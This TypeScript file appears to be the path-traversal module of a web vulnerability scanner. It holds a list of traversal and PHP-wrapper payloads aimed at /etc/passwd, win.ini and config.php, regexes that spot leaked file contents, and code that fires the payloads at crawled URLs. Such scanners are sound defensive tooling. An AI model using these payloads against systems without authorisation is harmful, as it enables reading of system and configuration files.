import axios from 'axios';
import { DiscoveredPage } from '../../discovery/crawler';
import { CreateVulnerabilityInput } from '../../../db/models/vulnerability';
import { Scanner } from '../scannerRegistry';

// Path traversal payloads
const TRAVERSAL_PAYLOADS = [
  '../../../etc/passwd',
  '../../../../etc/passwd',
  '../../../../../etc/passwd',
  '..%2F..%2F..%2Fetc%2Fpasswd',          // URL encoded
  '..%252F..%252F..%252Fetc%252Fpasswd',   // Double encoded
  '....//....//....//etc/passwd',           // Filter bypass
  '.././.././.././etc/passwd',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  // Windows
  '..\\..\\..\\windows\\win.ini',
  '..%5C..%5C..%5Cwindows%5Cwin.ini',
  // PHP wrappers
  'php://filter/convert.base64-encode/resource=/etc/passwd',
  'php://filter/read=convert.base64-encode/resource=../config.php',
  'file:///etc/passwd',
];

// Success indicators in response
const LFI_SUCCESS_PATTERNS = [
  { pattern: /root:.*:0:0:/,            os: 'Linux',   file: '/etc/passwd' },
  { pattern: /\[fonts\]\s*\[extensions\]/i, os: 'Windows', file: 'win.ini' },
  { pattern: /\[boot loader\]/i,         os: 'Windows', file: 'boot.ini' },
  { pattern: /daemon:.*:1:/,             os: 'Linux',   file: '/etc/passwd' },
  { pattern: /sshd:.*:\/usr\/sbin/,      os: 'Linux',   file: '/etc/passwd' },
  { pattern: /mysql:.*:\/var\/lib/,      os: 'Linux',   file: '/etc/passwd' },
  // PHP source code leak
  { pattern: /\<\?php/i,                 os: 'Any',     file: 'PHP source' },
  { pattern: /\$_GET\[|\\$_POST\[/,      os: 'Any',     file: 'PHP source' },
];

// Parameters that might be used for file inclusion
const FILE_PARAMS = [
  'file', 'page', 'include', 'path', 'template', 'view', 'module',
  'lang', 'language', 'locale', 'doc', 'document', 'load', 'read',
  'content', 'layout', 'section', 'chapter', 'download', 'filename',
  'filepath', 'img', 'image', 'src', 'resource', 'theme',
];

function detectLfi(body: string): { pattern: RegExp; os: string; file: string } | null {
  for (const check of LFI_SUCCESS_PATTERNS) {
    if (check.pattern.test(body)) return check;
  }
  return null;
}

export const pathTraversalScanner: Scanner = {
  name: 'path-traversal',

  async run(page: DiscoveredPage): Promise<CreateVulnerabilityInput[]> {
    const findings: CreateVulnerabilityInput[] = [];
    const tested = new Set<string>();

    // ── 1. Test file-like URL parameters ────────────────────────────────────
    const fileParams = page.params.filter(p =>
      FILE_PARAMS.some(fp => p.name.toLowerCase().includes(fp))
    );

    // Also test all params if URL looks like a file server
    const urlLooksLikeFile = /\.(php|asp|aspx|jsp|cgi)\?|\/download\/|\/file\/|\/static\/|\/assets\//.test(page.url);
    const paramsToTest = urlLooksLikeFile ? page.params : fileParams;

    for (const param of paramsToTest) {
      if (tested.has(param.name)) continue;

      for (const payload of TRAVERSAL_PAYLOADS.slice(0, 8)) {
        try {
          const url = new URL(page.url);
          url.searchParams.set(param.name, payload);

          const res = await axios.get(url.toString(), {
            timeout: 8_000,
            validateStatus: () => true,
            headers: { 'User-Agent': 'SecurityCopilot/1.0' },
            transformResponse: [(d) => d],
          });

          const body = String(res.data ?? '');
          const hit = detectLfi(body);

          if (hit && res.status === 200) {
            tested.add(param.name);
            findings.push({
              scanId: '',
              type: 'path-traversal',
              severity: 'critical',
              title: `Path traversal / LFI in parameter "${param.name}" — file content leaked`,
              rawEvidence: {
                url: url.toString(),
                parameter: param.name,
                payload,
                fileDetected: hit.file,
                osDetected: hit.os,
                snippet: body.slice(0, 300),
                statusCode: res.status,
              },
              cvssScore: 9.1,
              cweId: 'CWE-22',
            });
            break;
          }
        } catch { /* skip */ }
      }
    }

    // ── 2. Test URL path itself ──────────────────────────────────────────────
    // e.g. /files/report.pdf → /files/../../../etc/passwd
    const urlPath = new URL(page.url).pathname;
    if (urlPath.length > 1 && urlPath.includes('/')) {
      const segments = urlPath.split('/').filter(Boolean);
      if (segments.length > 0) {
        // Replace last segment with traversal payload
        for (const payload of TRAVERSAL_PAYLOADS.slice(0, 4)) {
          try {
            const testUrl = new URL(page.url);
            testUrl.pathname = '/' + segments.slice(0, -1).join('/') + '/' + payload;

            const res = await axios.get(testUrl.toString(), {
              timeout: 8_000, validateStatus: () => true,
              headers: { 'User-Agent': 'SecurityCopilot/1.0' },
              transformResponse: [(d) => d],
            });

            const body = String(res.data ?? '');
            const hit = detectLfi(body);

            if (hit && res.status === 200) {
              findings.push({
                scanId: '',
                type: 'path-traversal',
                severity: 'critical',
                title: `Path traversal in URL path — file content leaked`,
                rawEvidence: {
                  originalUrl: page.url,
                  testUrl: testUrl.toString(),
                  payload,
                  fileDetected: hit.file,
                  osDetected: hit.os,
                  snippet: body.slice(0, 300),
                },
                cvssScore: 9.1,
                cweId: 'CWE-22',
              });
              break;
            }
          } catch { /* skip */ }
        }
      }
    }

    return findings;
  },
};
